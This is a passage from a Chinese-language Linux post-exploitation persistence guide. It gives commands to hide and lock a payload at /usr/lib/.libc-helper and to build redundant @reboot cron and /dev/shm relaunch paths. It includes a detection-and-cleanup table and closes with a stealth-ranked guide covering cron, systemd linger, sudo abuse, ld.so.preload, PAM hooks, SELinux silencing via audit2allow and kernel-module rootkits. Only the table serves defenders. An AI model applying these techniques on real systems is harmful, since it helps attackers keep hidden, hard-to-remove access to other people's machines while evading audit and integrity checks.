chown root:root /usr/lib/.libc-helper && chmod 000 /usr/lib/.libc-helper
chattr +i /usr/lib/.libc-helper && lsattr /usr/lib/.libc-helper
setfacl -m u:root:rwx /usr/lib/.libc-helper && getfacl /usr/lib/.libc-helper
chmod 700 /usr/lib/.cache
```
- **注意点**：`chmod 000` 后自己执行需 root（靠 `CAP_DAC_OVERRIDE`）；`chattr +i` 后改文件报 `Operation not permitted`，先 `chattr -i`。清场顺序永远是 `-i` → 删除。
### 13.4 双路径冗余（主备互不依赖）
```bash
(crontab -l 2>/dev/null; echo '@reboot /bin/bash -c "sleep 120; /bin/bash /dev/shm/.x"') | crontab -
cat > /usr/lib/.cache/rotate.sh <<'EOF'
#!/bin/bash
for p in /dev/shm/.x /tmp/.x; do [ -x "$p" ] || cp -f /usr/lib/.libc-helper "$p" 2>/dev/null; done
/bin/bash /dev/shm/.x >/dev/null 2>&1 &
EOF
chmod 755 /usr/lib/.cache/rotate.sh
systemctl list-timers --all | grep cache-rotate; crontab -l | grep reboot    # 两条链路都在
```
- **设计原则**：主备的落盘点、权限主体、触发机制三者都不同（systemd↔cron、root↔user、时间驱动↔事件驱动）。只拆一条会被另一条重建；清场必须两条一起拆，再跑 `ps`/`ss`/`systemctl` 复核。
## 14. 检测对照表

| 手法 | 检测点（路径 / 日志 / 命令） | 清理命令 |
|------|------------------------------|----------|
| cron | `/var/spool/cron/*`、`/etc/cron.d/*`、syslog 的 `CRON` 行、`/var/log/cron`；`crontab -l -u <u>` | `crontab -u <u> -l \| grep -v PAT \| crontab -u <u> -`；`rm -f /etc/cron.d/<f>`；`systemctl reload cron crond` |
| systemd | `systemctl list-unit-files --state=enabled`、`ls -la /etc/systemd/system/*.service`、`systemctl list-timers --all`、`ls /var/lib/systemd/linger` | `systemctl disable --now <u>`；`rm -f /etc/systemd/system/<u>.{service,timer}`；`systemctl daemon-reload` |
| ld.so.preload | `cat /etc/ld.so.preload`、`lsattr`、`cat /proc/self/maps`、`dpkg -S`/`rpm -qf` 无归属 | `chattr -i /etc/ld.so.preload && rm -f /etc/ld.so.preload <so>` |
| PAM | `grep -rn -e pam_exec -e pam_permit /etc/pam.d/`、`rpm -V pam`、`debsums pam`、`strings /lib/*/security/pam_unix.so` | `sed -i '/pamhook\|pam_permit/d' /etc/pam.d/*`；`cp -a <bak> pam_unix.so` |
| SSH | `ls -la ~/.ssh/`、`grep -rn AAAA ~ /root /home --include=authorized_keys`、`sshd -T \| grep -i authorizedkeyscommand`、auth.log 的 `Accepted publickey` | `sed -i '/<mark>/d' ~/.ssh/authorized_keys`；`sed -i '/AuthorizedKeysCommand/d' /etc/ssh/sshd_config && sshd -t && systemctl reload sshd` |
| 内核模块 | `lsmod`、`dmesg \| grep -i -e 'out-of-tree' -e loaded`、`ls /sys/module` 与 `/proc/modules` 计数、`grep -i getdents /proc/kallsyms` | `rmmod <m>`；`rm -f /lib/modules/$(uname -r)/extra/<m>.ko`；`depmod -a` |
| rc.local/SysV | `ls -la /etc/rc.local`、`systemctl status rc-local`、`ls /etc/rc*.d/`、`ls -la /etc/init.d/` | `systemctl disable --now rc-local`；`rm -f /etc/rc.local /etc/init.d/<s>`；`update-rc.d -f <s> remove` |
| shell rc | `grep -rn -e 'dev/shm' -e '/dev/tcp' -e setsid ~/.bashrc ~/.profile /etc/profile /etc/profile.d/`、`stat -c %y` | `sed -i '/<pat>/d' ~/.bashrc ~/.profile`；`rm -f /etc/profile.d/<f>` |
| inetd/xinetd | `ss -lntp`、`grep -v '^#' /etc/xinetd.d/*`、`cat /etc/inetd.conf`、`/var/log/secure` | `rm -f /etc/xinetd.d/<s>`；`sed -i '/<port>/d' /etc/inetd.conf`；重启 inetd 系 |
| 动态链接器 | `patchelf --print-rpath <bin>`、`readelf -d <bin>`、`grep -rn LD_PRELOAD /etc/environment /etc/profile.d`、`debsums -s libc6` | `patchelf --remove-rpath <bin>`；`cp -a <bak> libc.so.6 && ldconfig`；`sed -i '/LD_PRELOAD/d' /etc/environment` |
| udev | `ls -la /etc/udev/rules.d/`、`grep -rn 'RUN+=' /etc/udev/rules.d/`、`journalctl -u systemd-udevd` | `rm -f /etc/udev/rules.d/<f>`；`udevadm control --reload-rules && udevadm trigger` |
| MOTD/登录钩子 | `ls -la /etc/update-motd.d/`、`cat /etc/profile.d/*.sh`、`ls -la ~/.ssh/rc`、`grep -i PermitUserRC /etc/ssh/sshd_config` | `rm -f /etc/update-motd.d/<f> ~/.ssh/rc`；`update-motd --force` |
| 全局兜底 | `find / -xdev \( -name '*.so' -o -name '.*' \) -newermt '-7 days' -type f`；`dpkg -V`；`rpm -Va`；`debsums -c`；`aide --check` | 按上面逐行拆，末尾 `find / -xdev -perm -4000 -newermt '-7 days'` 复核 setuid 残留 |
## 15. 选型（8 条）

1. **普通用户 + Debian/Ubuntu**：`crontab @reboot` + `~/.bashrc` 双写。零特权、`crontab` 是 setuid 程序，日志只留 `CMD` 行，无文件写审计。
2. **普通用户 + RHEL/Rocky**：`systemd --user` + `loginctl enable-linger`。home 内 unit 不在 auditd 默认监控键内；linger 会在 `/var/lib/systemd/linger/` 留一个空文件，这是唯一明显痕迹。
3. **sudo 受限（只放行个别命令）**：先 `sudo -l`，命中 `systemctl`/`tee`/`vi`/`find`/`tar` 任一条即可落 system unit：`sudo systemctl link /tmp/x.service`，或 `echo ... | sudo tee /etc/systemd/system/x.service`。别动 PAM（会连 sudo 一起锁死）。
4. **root + Debian/Ubuntu**：`/etc/ld.so.preload` + `/etc/cron.d` 双路径。前者一次写入覆盖全系统 setuid 程序；后者保证 preload 被删后仍有入口。Debian 默认无 `/etc/ld.so.preload`，文件一出现就被 `debsums`/`aide` 抓到。
5. **root + RHEL + SELinux enforcing**：优先 `systemd` 系统 unit（`init_t` 域自带放行，不产 AVC）；PAM `.so` 替换与 `pam_exec` 钩子会写 `AVC denied` 到 `/var/log/audit/audit.log`，需 `audit2allow -M mypol` 补策略才静默。
6. **Alpine / musl 精简镜像**：`/etc/local.d/x.start` + `rc-update add local default`；或 `/etc/inittab` 加 `ttyS0::respawn:/bin/sh /dev/shm/.x`。musl 不读 `/etc/ld.so.preload`，§3 与 §13.2 在此环境失效。
7. **容器内（无 systemd、PID 1 被替换）**：改镜像 entrypoint/CMD 调用的启动脚本、`/etc/profile.d/`、已有 `~/.bashrc`；K8s 侧改 `lifecycle.postStart` 或 `command:`。落盘点选 `/tmp`、`/dev/shm`（`emptyDir` 挂载时存活到 Pod 生命周期结束）。
8. **隐蔽优先的排序**：内核模块（getdents 钩子 + 自身 `list_del`）> PAM 钩子 > `ld.so.preload` > systemd 隐藏命名单元 > cron。稳定性与隐蔽性相反排序：远程机器从 preload 起步，逐级上升到模块，每级上完立刻开第二个会话验证。
